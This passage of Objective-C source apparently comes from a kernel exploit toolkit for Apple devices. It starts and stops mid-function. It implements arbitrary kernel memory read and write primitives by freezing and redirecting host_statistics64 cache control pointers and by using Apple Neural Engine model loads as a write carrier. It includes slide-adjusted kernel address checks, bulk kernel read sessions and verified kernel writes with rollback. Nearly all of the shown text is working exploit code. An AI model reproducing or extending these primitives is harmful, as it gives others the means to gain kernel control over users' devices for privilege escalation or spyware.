            if (relayRearmedCheck) relayRestored = relayRearmedCheck;

            // Leave the shared cache in its normal, unfrozen state even when
            // the comparison failed.
            NSError *finalCurrentError = nil;
            NSError *finalLastError = nil;
            BOOL finalCurrent = [self zero64AtAddress:control + 8
                                                error:&finalCurrentError];
            BOOL finalLast = [self zero64AtAddress:control
                                             error:&finalLastError];
            if (finalCurrent && finalLast) usleep(900 * 1000);
            resetCurrent = resetCurrent && finalCurrent;
            resetLast = resetLast && finalLast;
            controlsRearmed = finalCurrent && finalLast;
            if (!finalCurrent && !resetCurrentError)
                resetCurrentError = finalCurrentError;
            if (!finalLast && !resetLastError)
                resetLastError = finalLastError;
            [self emit:[NSString stringWithFormat:
                @"KREAD RESTORE_REFRESH profile=%s frozen=%d verified=%d controls_rearmed=%d",
                _profile->identifier, refreshFreezeCurrent, restoreVerified,
                controlsRearmed]];
        }
    }
    uint64_t restoreMs = ElapsedMilliseconds(restoreStart);
    BOOL restoredSaved = relayRestored && DurableWriteData(
        [self relayArtifactURL:@"krw-relay-restored.bin"], relayRestored);

    [self emit:[NSString stringWithFormat:
        @"kread64 copyout observed=%@ low=0x%08x high=0x%08x after_saved=%d restore_mode=%@ restore_issued=%d restore_verified=%d restored_saved=%d controls_rearmed=%d carrier_ms=%llu restore_ms=%llu total_ms=%llu",
        Hex64(decoded), relayAfter ? Read32(relayAfter, 0x48) : 0,
        relayAfter ? Read32(relayAfter, 0x90) : 0, afterSaved,
        _readPrimeOnly ? @"natural-refresh" :
            (h12NativeReadCarrier ? @"refresh-verified" : @"exact"),
        restoreIssued, restoreVerified, restoredSaved, controlsRearmed,
        carrierMs, restoreMs, ElapsedMilliseconds(readStart)]];

    if (!restoreIssued) {
        return [self fail:[NSString stringWithFormat:
            @"relay %@ failed: %@",
            _readPrimeOnly ? @"natural refresh" : @"restore",
            firstRestoreError.localizedDescription ?: @"unknown"]
                         code:38 error:error];
    }
    if (!restoreVerified) {
        return [self fail:_readPrimeOnly ?
            @"relay natural-refresh verification failed" :
            @"relay exact-restore verification failed"
                         code:39 error:error];
    }
    if (!resetCurrent || !resetLast || !controlsRearmed) {
        NSError *resetError = resetCurrentError ?: resetLastError;
        return [self fail:[NSString stringWithFormat:
            @"relay control reset failed: %@",
            resetError.localizedDescription ?: @"host_statistics64 rearm failed"]
                         code:40 error:error];
    }
    if (!result) {
        return [self fail:[NSString stringWithFormat:@"read transport failure: %@",
            transportError.localizedDescription ?: @"unknown"]
                         code:41 error:error];
    }
    if (!relayAfter) {
        return [self fail:[NSString stringWithFormat:
            @"HOST_VM_INFO64 copyout failed kr=0x%x count=%u",
            copyoutReturn, copyoutCount] code:42 error:error];
    }
    BOOL completedLoad = !result.exceptionRaised && result.loaded &&
        result.programHandle != 0;
    BOOL relayTouched = NO;
    for (NSUInteger i = 0;
         i < sizeof(restoreOffsets) / sizeof(restoreOffsets[0]); ++i) {
        NSUInteger offset = restoreOffsets[i];
        if (Read64(relayBefore, offset) != Read64(relayAfter, offset)) {
            relayTouched = YES;
            break;
        }
    }
    NSNumber *underlying = [result.loadError.userInfo[
        @"_ANEErrorUnderlyingStatus"] isKindOfClass:NSNumber.class]
        ? result.loadError.userInfo[@"_ANEErrorUnderlyingStatus"] : nil;
    NSNumber *stage = [result.loadError.userInfo[
        @"_ANEErrorLoadStage"] isKindOfClass:NSNumber.class]
        ? result.loadError.userInfo[@"_ANEErrorLoadStage"] : nil;
    BOOL knownReject = result.loadError.code == 6 ||
        ((result.loadError.code == 53 || result.loadError.code == 59) &&
         (underlying.unsignedIntValue == 1 ||
          underlying.unsignedIntValue == 0x13) &&
         (!stage || stage.unsignedIntValue == 4));
    BOOL expectedPostStoreReject = relayTouched && !result.exceptionRaised &&
        !result.loaded && result.programHandle == 0 && result.loadError &&
        [result.loadError.domain isEqualToString:
            @"com.apple.appleneuralengine"] && knownReject;
    if (!completedLoad && !expectedPostStoreReject) {
        return [self fail:[NSString stringWithFormat:
            @"kread64 rejected: loaded=%d handle=%llu low=0x%08x high=0x%08x metadata=%u/%u error=%@",
            result.loaded, result.programHandle, Read32(relayAfter, 0x48),
            Read32(relayAfter, 0x90), result.numInputs, result.numOutputs,
            result.errorChain ?: @"none"] code:43 error:error];
    }

    if (value) *value = decoded;
    [self emit:[NSString stringWithFormat:
        @"kread64 PASS target=%@ value=%@ low=0x%08x high=0x%08x direct_copyout=1 relay_restore_mode=%@ transport=%@ setup_ms=%llu preflight_ms=%llu carrier_ms=%llu restore_ms=%llu total_ms=%llu",
        Hex64(address), Hex64(decoded), Read32(relayAfter, 0x48),
        Read32(relayAfter, 0x90),
        _readPrimeOnly ? @"natural-refresh" : @"exact",
        completedLoad ? @"loaded" : [NSString stringWithFormat:
            @"post-store-code%ld-underlying%u-stage%u",
            (long)result.loadError.code, underlying.unsignedIntValue,
            stage.unsignedIntValue], setupMs, preflightMs, carrierMs,
        restoreMs, ElapsedMilliseconds(readStart)]];
    return YES;
}

#pragma mark - Acknowledged bulk cache session

- (BOOL)isBulkReadSessionActive {
    return _bulkReadSessionActive;
}

- (BOOL)beginBulkReadSessionWithError:(NSError **)error {
    if (_bulkReadSessionActive) {
        return [self fail:@"a bulk kernel read session is already open"
                         code:84 error:error];
    }
    if (!self.ready ||
        !(self.capabilities & KRWCapabilityArbitraryMappedRead) ||
        !(self.capabilities & KRWCapabilityArbitraryMappedWrite)) {
        return [self fail:
            @"bulk session requires initialized mapped read/write"
                         code:84 error:error];
    }

    uint64_t control = 0;
    uint64_t originalData = 0;
    uint64_t ackControl = 0;
    uint64_t ackOriginalData = 0;
    uint64_t primaryPointerField = 0;
    uint64_t imageEnd = 0;
    uint64_t originalEnd = 0;
    uint64_t ackOriginalEnd = 0;
    const size_t windowSize =
        (size_t)_profile->bulkReadCount * sizeof(uint32_t);
    const size_t ackWindowSize =
        (size_t)_profile->bulkReadAckCount * sizeof(uint32_t);
    if (_profile->bulkReadControlBase == 0 ||
        _profile->bulkReadDataBase == 0 ||
        _profile->bulkReadFlavor == 0 ||
        _profile->bulkReadCount == 0 ||
        _profile->bulkReadAckControlBase == 0 ||
        _profile->bulkReadAckDataBase == 0 ||
        _profile->bulkReadAckFlavor == 0 ||
        _profile->bulkReadAckCount == 0 ||
        _profile->bulkReadCount > kTerminusHostVMInfo64Count ||
        _profile->bulkReadAckCount > kTerminusHostVMInfo64Count ||
        windowSize != 16 || ackWindowSize < sizeof(uint64_t) ||
        ackWindowSize > kKernelPageSize ||
        __builtin_add_overflow(_profile->bulkReadControlBase,
                               self.slide, &control) ||
        __builtin_add_overflow(_profile->bulkReadDataBase,
                               self.slide, &originalData) ||
        __builtin_add_overflow(_profile->bulkReadAckControlBase,
                               self.slide, &ackControl) ||
        __builtin_add_overflow(_profile->bulkReadAckDataBase,
                               self.slide, &ackOriginalData) ||
        __builtin_add_overflow(control, 0x18ULL, &primaryPointerField) ||
        __builtin_add_overflow(self.runtimeKernelBase, _profile->imageSize,
                               &imageEnd) ||
        __builtin_add_overflow(originalData, windowSize, &originalEnd) ||
        __builtin_add_overflow(ackOriginalData, ackWindowSize,
                               &ackOriginalEnd) ||
        control < self.runtimeKernelBase || control + 0x28 > imageEnd ||
        originalData < self.runtimeKernelBase || originalEnd > imageEnd ||
        ackControl < self.runtimeKernelBase || ackControl + 0x28 > imageEnd ||
        ackOriginalData < self.runtimeKernelBase || ackOriginalEnd > imageEnd ||
        ackControl == control || ackOriginalData == originalData ||
        primaryPointerField < self.runtimeKernelBase ||
        primaryPointerField + ackWindowSize > imageEnd) {
        return [self fail:@"bulk cache address invariant failed"
                         code:84 error:error];
    }

    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    NSData *prime = HostStatisticsCacheCopy(
        _profile->bulkReadFlavor, _profile->bulkReadCount,
        kHostVMInfo64PrimeCalls, &hostReturn, &hostCount);
    if (!prime || prime.length != windowSize) {
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache prime failed kr=0x%x count=%u",
            hostReturn, hostCount] code:84 error:error];
    }
    NSData *ackPrime = HostStatisticsCacheCopy(
        _profile->bulkReadAckFlavor, _profile->bulkReadAckCount,
        kHostVMInfo64PrimeCalls, &hostReturn, &hostCount);
    if (!ackPrime || ackPrime.length != ackWindowSize) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache prime failed kr=0x%x count=%u",
            hostReturn, hostCount] code:84 error:error];
    }

    // Publish cleanup state before either record is frozen. A carrier error
    // can still leave its mapped store visible, so teardown must be able to
    // restore a partially configured session.
    _bulkReadSessionActive = YES;
    _bulkReadControl = control;
    _bulkReadOriginalData = originalData;
    _bulkReadCurrentData = originalData;
    _bulkReadPointerUncertain = NO;
    _bulkReadAckControl = ackControl;
    _bulkReadAckOriginalData = ackOriginalData;
    _bulkReadAckCurrentData = ackOriginalData;
    _bulkReadAckPointerUncertain = NO;
    _bulkReadAckReady = NO;
    _bulkReadWindowCount = 0;
    _bulkReadPointerPollCount = 0;
    _bulkReadValuePollCount = 0;
    _bulkReadSessionStartTicks = mach_absolute_time();

    NSError *ackError = nil;
    BOOL freezeAckLast = [self write64MaxAtAddress:ackControl
                                             value:UINT64_MAX
                                             error:&ackError];
    BOOL freezeAckCurrent = freezeAckLast &&
        [self write64MaxAtAddress:ackControl + 8 value:0x100
                            error:&ackError];
    NSData *ackFrozen = freezeAckCurrent ? HostStatisticsCacheCopy(
        _profile->bulkReadAckFlavor, _profile->bulkReadAckCount, 1,
        &hostReturn, &hostCount) : nil;
    if (!ackFrozen || ackFrozen.length != ackWindowSize) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache freeze failed: %@; "
             "kr=0x%x count=%u cleanup=%@%@",
            ackError.localizedDescription ?: @"unknown", hostReturn,
            hostCount, cleaned ? @"PASS" : @"FAIL",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }

    _bulkReadAckPointerUncertain = YES;
    KRWModelLoadResult *ackZeroResult = nil;
    KRWModelLoadResult *ackMaxResult = nil;
    BOOL redirected = NO;
    if (UsesComposedExactWrite(_profile) && _profile->zeroMapCount == 1) {
        // H12's carrier returns only after both stores are visible, so its
        // successful zero load can be released as soon as the cache confirms
        // the final pointer.
        redirected = [self bootstrapWrite64AtAddress:ackControl + 0x18
                                               value:primaryPointerField
                                      zeroLoadResult:&ackZeroResult
                                       maxLoadResult:&ackMaxResult
                                               error:&ackError];
    } else {
        // H18 must retain its bounded settle here: this cache cannot safely
        // observe its own temporarily zero pointer. iPad uses direct exact.
        redirected = [self write64AtAddress:ackControl + 0x18
                                      value:primaryPointerField
                                      error:&ackError];
    }
    uint64_t observedPointer = 0;
    if (redirected) {
        _bulkReadAckCurrentData = primaryPointerField;
        _bulkReadAckPointerUncertain = NO;
        redirected = [self copyBulkReadAcknowledgedPointer:&observedPointer
                                                     error:&ackError];
        if (redirected && observedPointer != originalData) {
            // A previously interrupted session (or a different kernel state)
            // can leave the primary cache pointed somewhere other than the
            // profile's data base.  Adopt the observed pointer as this
            // session's baseline: every read retargets it before a copyout
            // and teardown restores this observed value, so nothing depends
            // on the profile value matching the live kernel state.
            uint64_t observedEnd = 0;
            BOOL adoptable =
                IsCanonicalKernelAddress(observedPointer) &&
                !__builtin_add_overflow(observedPointer,
                                        (uint64_t)windowSize - 1,
                                        &observedEnd) &&
                IsCanonicalKernelAddress(observedEnd);
            if (adoptable) {
                [self emit:[NSString stringWithFormat:
                    @"KBULK ADOPT primary=%@ expected=%@",
                    Hex64(observedPointer), Hex64(originalData)]];
                originalData = observedPointer;
                _bulkReadOriginalData = originalData;
                _bulkReadCurrentData = originalData;
            } else {
                redirected = NO;
                ackError = [NSError errorWithDomain:KRWErrorDomain code:84
                    userInfo:@{NSLocalizedDescriptionKey:
                        [NSString stringWithFormat:
                            @"acknowledgement cache observed %@ instead of %@",
                            Hex64(observedPointer), Hex64(originalData)]}];
            }
        }
        if (!redirected && !ackError) {
            ackError = [NSError errorWithDomain:KRWErrorDomain code:84
                userInfo:@{NSLocalizedDescriptionKey:
                    [NSString stringWithFormat:
                        @"acknowledgement cache observed %@ instead of %@",
                        Hex64(observedPointer), Hex64(originalData)]}];
        }
    }
    if (!redirected) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache redirect failed: %@; cleanup=%@%@",
            ackError.localizedDescription ?: @"unknown",
            cleaned ? @"PASS" : @"FAIL",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }
    [self releaseObservedLoadResult:ackZeroResult phase:@"ack-pointer-zero"];
    [self releaseObservedLoadResult:ackMaxResult phase:@"ack-pointer-max"];
    _bulkReadAckReady = YES;
    [self emit:[NSString stringWithFormat:
        @"KBULK ACK_READY control=%@ data=%@ observes=%@ flavor=%u count=%u",
        Hex64(ackControl), Hex64(ackOriginalData),
        Hex64(primaryPointerField), _profile->bulkReadAckFlavor,
        _profile->bulkReadAckCount]];

    NSError *freezeError = nil;
    BOOL freezeLast = [self write64MaxAtAddress:control
                                          value:UINT64_MAX
                                          error:&freezeError];
    BOOL freezeCurrent = freezeLast &&
        [self write64MaxAtAddress:control + 8 value:0x100
                            error:&freezeError];
    if (!freezeCurrent) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache freeze failed: %@; cleanup=%@%@",
            freezeError.localizedDescription ?: @"unknown",
            cleaned ? @"PASS" : @"FAIL",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }
    NSData *frozen = HostStatisticsCacheCopy(
        _profile->bulkReadFlavor, _profile->bulkReadCount, 1,
        &hostReturn, &hostCount);
    if (!frozen || frozen.length != windowSize) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk frozen-cache check failed kr=0x%x count=%u; cleanup=%@%@",
            hostReturn, hostCount, cleaned ? @"PASS" : @"FAIL",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }

    [self emit:[NSString stringWithFormat:
        @"KBULK BEGIN control=%@ data=%@ flavor=%u count=%u window=0x%lx ack=1",
        Hex64(control), Hex64(originalData), _profile->bulkReadFlavor,
        _profile->bulkReadCount, (unsigned long)windowSize]];
    [_transport beginBufferedJournal];
    _bulkReadBufferedLogging = YES;
    return YES;
}

- (BOOL)copyBulkReadAcknowledgedPointer:(uint64_t *)value
                                  error:(NSError **)error {
    if (!_bulkReadSessionActive || _bulkReadAckControl == 0 ||
        _profile->bulkReadAckFlavor == 0 ||
        _profile->bulkReadAckCount == 0) {
        return [self fail:@"bulk acknowledgement requested without a cache"
                         code:85 error:error];
    }
    if (_bulkReadPointerPollCount >= kBulkReadPollLimit) {
        return [self fail:@"bulk acknowledgement poll limit reached"
                         code:85 error:error];
    }
    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    NSData *snapshot = HostStatisticsCacheCopy(
        _profile->bulkReadAckFlavor, _profile->bulkReadAckCount, 1,
        &hostReturn, &hostCount);
    ++_bulkReadPointerPollCount;
    if (!snapshot || snapshot.length < sizeof(uint64_t)) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement copy failed kr=0x%x count=%u",
            hostReturn, hostCount] code:85 error:error];
    }
    uint64_t observed = 0;
    memcpy(&observed, snapshot.bytes, sizeof(observed));
    if (value) *value = observed;
    return YES;
}

- (BOOL)waitForBulkReadDataPointer:(uint64_t)value
                             phase:(NSString *)phase
                             error:(NSError **)error {
    uint64_t start = mach_absolute_time();
    uint64_t observed = 0;
    NSUInteger polls = 0;
    while (ElapsedMilliseconds(start) <= 1500) {
        NSError *pollError = nil;
        if (![self copyBulkReadAcknowledgedPointer:&observed
                                             error:&pollError]) {
            return [self fail:[NSString stringWithFormat:
                @"bulk pointer acknowledgement failed: %@",
                pollError.localizedDescription ?: @"unknown"]
                             code:85 error:error];
        }
        ++polls;
        if (observed == value) {
            [self emit:[NSString stringWithFormat:
                @"KBULK ACK phase=%@ value=%@ polls=%lu elapsed_ms=%llu",
                phase ?: @"retarget", Hex64(value), (unsigned long)polls,
                ElapsedMilliseconds(start)]];
            return YES;
        }
        usleep(1000);
    }
    return [self fail:[NSString stringWithFormat:
        @"bulk pointer acknowledgement timed out wanted=%@ observed=%@",
        Hex64(value), Hex64(observed)] code:85 error:error];
}

- (void)releaseObservedLoadResult:(KRWModelLoadResult *)result
                            phase:(NSString *)phase {
    if (!result || result.programHandle == 0) return;
    NSError *releaseError = nil;
    BOOL queued = [_transport acknowledgeObservedLoadResult:result
                                                       error:&releaseError];
    [self emit:[NSString stringWithFormat:
        @"KBULK LOAD_RELEASE phase=%@ handle=%llu queued=%d fallback=%d%@%@",
        phase ?: @"observed", result.programHandle, queued, !queued,
        releaseError ? @" error=" : @"",
        releaseError.localizedDescription ?: @""]];
}

- (BOOL)setBulkReadDataPointer:(uint64_t)value
                    forceExact:(BOOL)forceExact
                         phase:(NSString *)phase
                         error:(NSError **)error {
    if (!_bulkReadSessionActive || !_bulkReadAckReady) {
        return [self fail:@"bulk pointer update without an acknowledged session"
                         code:85 error:error];
    }
    if (!_bulkReadPointerUncertain && _bulkReadCurrentData == value) {
        return YES;
    }

    const uint64_t previous = _bulkReadCurrentData;
    const BOOL monotonic = !forceExact && !_bulkReadPointerUncertain &&
        value > previous;
    _bulkReadPointerUncertain = YES;
    BOOL issued = NO;
    NSString *route = nil;
    KRWModelLoadResult *zeroResult = nil;
    KRWModelLoadResult *maxResult = nil;
    if (monotonic) {
        route = @"monotonic-max";
        issued = [self write64MaxAtAddress:_bulkReadControl + 0x18
                                     value:value loadResult:&maxResult
                                     error:error];
    } else if (UsesComposedExactWrite(_profile)) {
        route = ComposedExactWriteRoute(_profile);
        // The acknowledgement cache treats the pointer field as data, so it
        // safely observes the zero+max pair without dereferencing the zero.
        issued = [self bootstrapWrite64AtAddress:_bulkReadControl + 0x18
                                           value:value
                                  zeroLoadResult:&zeroResult
                                   maxLoadResult:&maxResult
                                           error:error];
    } else {
        route = @"direct-exact";
        issued = [self write64AtAddress:_bulkReadControl + 0x18
                                  value:value error:error];
    }
    if (!issued) return NO;

    uint64_t waitStart = mach_absolute_time();
    if (![self waitForBulkReadDataPointer:value phase:phase error:error]) {
        return NO;
    }
    uint64_t settleMs = ElapsedMilliseconds(waitStart);
    [self releaseObservedLoadResult:zeroResult
                              phase:[NSString stringWithFormat:
                                  @"pointer-%@-zero", phase ?: @"retarget"]];
    [self releaseObservedLoadResult:maxResult
                              phase:[NSString stringWithFormat:
                                  @"pointer-%@-max", phase ?: @"retarget"]];
    _bulkReadCurrentData = value;
    _bulkReadPointerUncertain = NO;
    [self emit:[NSString stringWithFormat:
        @"KBULK POINTER phase=%@ from=%@ to=%@ route=%@ settle_ms=%llu ack=1",
        phase ?: @"retarget", Hex64(previous), Hex64(value), route,
        settleMs]];
    return YES;
}

- (BOOL)bulkReadAtAddress:(uint64_t)address
                   output:(void *)output
                     size:(size_t)size
                    error:(NSError **)error {
    if (!_bulkReadSessionActive) {
        return [self fail:@"bulk read requested without an open session"
                         code:85 error:error];
    }
    if (size == 0) return YES;
    if (!output || !IsCanonicalKernelAddress(address)) {
        return [self fail:@"bulk read received an invalid kernel range"
                         code:85 error:error];
    }
    uint64_t requestedEnd = 0;
    if (__builtin_add_overflow(address, (uint64_t)size - 1,
                               &requestedEnd) ||
        !IsCanonicalKernelAddress(requestedEnd)) {
        return [self fail:@"bulk read kernel range overflow"
                         code:85 error:error];
    }
    if (ElapsedMilliseconds(_bulkReadSessionStartTicks) >
        kBulkReadSessionLimitMilliseconds) {
        return [self fail:@"bulk session exceeded its 30 minute bound"
                         code:85 error:error];
    }

    uint8_t *destination = output;
    uint64_t cursor = address;
    size_t remaining = size;
    const uint64_t pageMask = kKernelPageSize - 1;
    const size_t windowSize =
        (size_t)_profile->bulkReadCount * sizeof(uint32_t);
    while (remaining != 0) {
        if (_bulkReadWindowCount >= kBulkReadWindowLimit) {
            return [self fail:@"bulk session window limit reached"
                             code:85 error:error];
        }
        uint64_t pageOffset = cursor & pageMask;
        size_t pageRemaining = (size_t)(kKernelPageSize - pageOffset);
        size_t amount = MIN(remaining, pageRemaining);
        amount = MIN(amount, windowSize);

        // The 16-byte flavor-3 record matches one allocator tag granule.
        // Align every copyout so the kernel memcpy cannot cross into a
        // differently tagged neighboring allocation.
        uint64_t windowStart = cursor & ~((uint64_t)windowSize - 1);
        size_t sourceOffset = (size_t)(cursor - windowStart);
        amount = MIN(amount, windowSize - sourceOffset);
        BOOL didRetarget = _bulkReadCurrentData != windowStart;
        if (didRetarget &&
            ![self setBulkReadDataPointer:windowStart forceExact:NO
                                    phase:@"read" error:error]) {
            return NO;
        }

        uint32_t words[kTerminusHostVMInfo64Count] = {0};
        mach_msg_type_number_t hostCount = 0;
        kern_return_t hostReturn = HostStatisticsFill(
            _profile->bulkReadFlavor, _profile->bulkReadCount, 1,
            words, &hostCount);
        if (hostReturn != KERN_SUCCESS ||
            hostCount != _profile->bulkReadCount) {
            return [self fail:[NSString stringWithFormat:
                @"bulk copyout %@ failed kr=0x%x count=%u",
                Hex64(windowStart), hostReturn, hostCount]
                             code:85 error:error];
        }
        memcpy(destination, (const uint8_t *)words + sourceOffset, amount);
        ++_bulkReadWindowCount;
        [self emit:[NSString stringWithFormat:
            @"KBULK WINDOW index=%lu source=%@ offset=0x%lx size=0x%lx retarget=%d",
            (unsigned long)_bulkReadWindowCount, Hex64(windowStart),
            (unsigned long)sourceOffset, (unsigned long)amount,
            didRetarget]];
        destination += amount;
        cursor += amount;
        remaining -= amount;
    }
    return YES;
}

- (BOOL)waitForBulkReadValue:(uint64_t)value
                   atAddress:(uint64_t)address
                       phase:(NSString *)phase
                       error:(NSError **)error {
    if (!_bulkReadSessionActive || !_bulkReadAckReady) {
        return [self fail:@"observed write requires an acknowledged bulk session"
                         code:87 error:error];
    }
    const size_t windowSize =
        (size_t)_profile->bulkReadCount * sizeof(uint32_t);
    uint64_t addressEnd = 0;
    uint64_t windowEnd = 0;
    if (__builtin_add_overflow(address, sizeof(uint64_t), &addressEnd) ||
        __builtin_add_overflow(_bulkReadCurrentData, windowSize, &windowEnd) ||
        address < _bulkReadCurrentData || addressEnd > windowEnd) {
        return [self fail:@"observed target is outside the current cache window"
                         code:87 error:error];
    }

    const size_t sourceOffset = (size_t)(address - _bulkReadCurrentData);
    uint64_t start = mach_absolute_time();
    uint64_t observed = 0;
    NSUInteger polls = 0;
    while (ElapsedMilliseconds(start) <= 1500) {
        if (_bulkReadValuePollCount >= kBulkReadPollLimit) {
            return [self fail:@"observed write poll limit reached"
                             code:87 error:error];
        }
        uint32_t words[kTerminusHostVMInfo64Count] = {0};
        mach_msg_type_number_t hostCount = 0;
        kern_return_t hostReturn = HostStatisticsFill(
            _profile->bulkReadFlavor, _profile->bulkReadCount, 1,
            words, &hostCount);
        ++_bulkReadValuePollCount;
        ++polls;
        if (hostReturn != KERN_SUCCESS ||
            hostCount != _profile->bulkReadCount) {
            return [self fail:[NSString stringWithFormat:
                @"observed write copy failed kr=0x%x count=%u",
                hostReturn, hostCount] code:87 error:error];
        }
        memcpy(&observed, (const uint8_t *)words + sourceOffset,
               sizeof(observed));
        if (observed == value) {
            [self emit:[NSString stringWithFormat:
                @"KBULK VALUE phase=%@ address=%@ value=%@ polls=%lu elapsed_ms=%llu",
                phase ?: @"write", Hex64(address), Hex64(value),
                (unsigned long)polls, ElapsedMilliseconds(start)]];
            return YES;
        }
        usleep(1000);
    }
    return [self fail:[NSString stringWithFormat:
        @"observed write timed out address=%@ wanted=%@ observed=%@",
        Hex64(address), Hex64(value), Hex64(observed)] code:87 error:error];
}

- (BOOL)observedWrite64AtAddress:(uint64_t)address
                           value:(uint64_t)value
                           error:(NSError **)error {
    if (!_bulkReadSessionActive || !_bulkReadAckReady) {
        return [self fail:@"observed write requires an acknowledged bulk session"
                         code:87 error:error];
    }
    uint64_t addressEnd = 0;
    if ((address & 7) != 0 || !IsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, sizeof(uint64_t), &addressEnd) ||
        !IsCanonicalKernelAddress(addressEnd - 1)) {
        return [self fail:@"observed write requires a canonical aligned qword"
                         code:87 error:error];
    }

    const size_t primaryWindow =
        (size_t)_profile->bulkReadCount * sizeof(uint32_t);
    const size_t ackWindow =
        (size_t)_profile->bulkReadAckCount * sizeof(uint32_t);
    const struct {
        uint64_t start;
        size_t size;
    } protectedRanges[] = {
        {_bulkReadControl, 0x28},
        {_bulkReadAckControl, 0x28},
        {_bulkReadOriginalData, primaryWindow},
        {_bulkReadAckOriginalData, ackWindow},
    };
    for (NSUInteger i = 0;
         i < sizeof(protectedRanges) / sizeof(protectedRanges[0]); ++i) {
        uint64_t protectedEnd = 0;
        if (protectedRanges[i].start != 0 &&
            !__builtin_add_overflow(protectedRanges[i].start,
                                    protectedRanges[i].size,
                                    &protectedEnd) &&
            address < protectedEnd && addressEnd > protectedRanges[i].start) {
            return [self fail:@"observed target overlaps bulk-session state"
                             code:87 error:error];
        }
    }

    uint64_t baseline = 0;
    if (![self bulkReadAtAddress:address output:&baseline
                            size:sizeof(baseline) error:error]) {
        return NO;
    }
    if (baseline == value) {
        [self emit:[NSString stringWithFormat:
            @"KBULK WRITE address=%@ value=%@ route=already-equal verified=1",
            Hex64(address), Hex64(value)]];
        return YES;
    }

    uint64_t writeStart = mach_absolute_time();
    NSError *writeError = nil;
    KRWModelLoadResult *zeroResult = nil;
    KRWModelLoadResult *maxResult = nil;
    NSString *route = nil;
    BOOL issued = NO;
    const BOOL h12DirectZero = _profile->hwxCPUSubtype == 3 &&
        _profile->zeroMapCount == 1 && value == 0;
    if (h12DirectZero) {
        // H12's native zero carrier can publish parser residue after the
        // zero store. Its sealed direct writer has a dedicated exact-zero
        // route, so retain that route for a requested final zero.
        route = @"h12-direct-zero";
        issued = [self write64AtAddress:address value:value
                                  error:&writeError];
    } else if (value == UINT64_MAX) {
        route = @"max-no-zero";
        issued = [self write64MaxAtAddress:address value:value
                                 loadResult:&maxResult error:&writeError];
    } else if (UsesComposedExactWrite(_profile)) {
        route = ComposedExactWriteRoute(_profile);
        issued = [self bootstrapWrite64AtAddress:address value:value
                                  zeroLoadResult:&zeroResult
                                   maxLoadResult:&maxResult
                                           error:&writeError];
    } else {
        route = @"direct-exact";
        issued = [self write64AtAddress:address value:value
                                  error:&writeError];
    }
    BOOL verified = issued &&
        [self waitForBulkReadValue:value atAddress:address
                            phase:@"write" error:&writeError];
    if (verified) {
        [self releaseObservedLoadResult:zeroResult phase:@"value-write-zero"];
        [self releaseObservedLoadResult:maxResult phase:@"value-write-max"];
        [self emit:[NSString stringWithFormat:
            @"KBULK WRITE address=%@ from=%@ to=%@ route=%@ verified=1 elapsed_ms=%llu",
            Hex64(address), Hex64(baseline), Hex64(value), route,
            ElapsedMilliseconds(writeStart)]];
        return YES;
    }

    // A rejected or early-returning carrier can still publish a store. Put
    // the exact value observed on entry back and prove the rollback.
    NSError *rollbackError = nil;
    KRWModelLoadResult *rollbackZero = nil;
    KRWModelLoadResult *rollbackMax = nil;
    BOOL rollbackIssued = NO;
    const BOOL h12RollbackZero = _profile->hwxCPUSubtype == 3 &&
        _profile->zeroMapCount == 1 && baseline == 0;
    if (h12RollbackZero) {
        rollbackIssued = [self write64AtAddress:address value:baseline
                                          error:&rollbackError];
    } else if (baseline == UINT64_MAX) {
        rollbackIssued = [self write64MaxAtAddress:address value:baseline
                                         loadResult:&rollbackMax
                                              error:&rollbackError];
    } else if (UsesComposedExactWrite(_profile)) {
        rollbackIssued = [self bootstrapWrite64AtAddress:address
                                                   value:baseline
                                          zeroLoadResult:&rollbackZero
                                           maxLoadResult:&rollbackMax
                                                   error:&rollbackError];
    } else {
        rollbackIssued = [self write64AtAddress:address value:baseline
                                          error:&rollbackError];
    }
    BOOL rollbackVerified = rollbackIssued &&
        [self waitForBulkReadValue:baseline atAddress:address
                            phase:@"rollback" error:&rollbackError];
    if (rollbackVerified) {
        [self releaseObservedLoadResult:rollbackZero
                                  phase:@"value-rollback-zero"];
        [self releaseObservedLoadResult:rollbackMax
                                  phase:@"value-rollback-max"];
    }
    return [self fail:[NSString stringWithFormat:
        @"observed write failed: %@; rollback=%@%@",
        writeError.localizedDescription ?: @"carrier or verification failure",
        rollbackVerified ? @"PASS" : @"FAIL",
        rollbackError ? [NSString stringWithFormat:@" (%@)",
            rollbackError.localizedDescription] : @""]
                     code:87 error:error];
}

- (BOOL)observedWriteBufferAtAddress:(uint64_t)address
                               input:(const void *)input
                                size:(size_t)size
                               error:(NSError **)error {
    if (size == 0) return YES;
    if (!_bulkReadSessionActive || !_bulkReadAckReady) {
        return [self fail:@"observed buffer write requires an acknowledged session"
                         code:89 error:error];
    }
    uint64_t last = 0;
    if (!input || size > kObservedWriteBufferLimit ||
        !IsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &last) ||
        !IsCanonicalKernelAddress(last)) {
        return [self fail:@"observed buffer write has an invalid range"
                         code:89 error:error];
    }

    uint64_t shadowStart = address & ~7ULL;
    uint64_t shadowLast = last & ~7ULL;
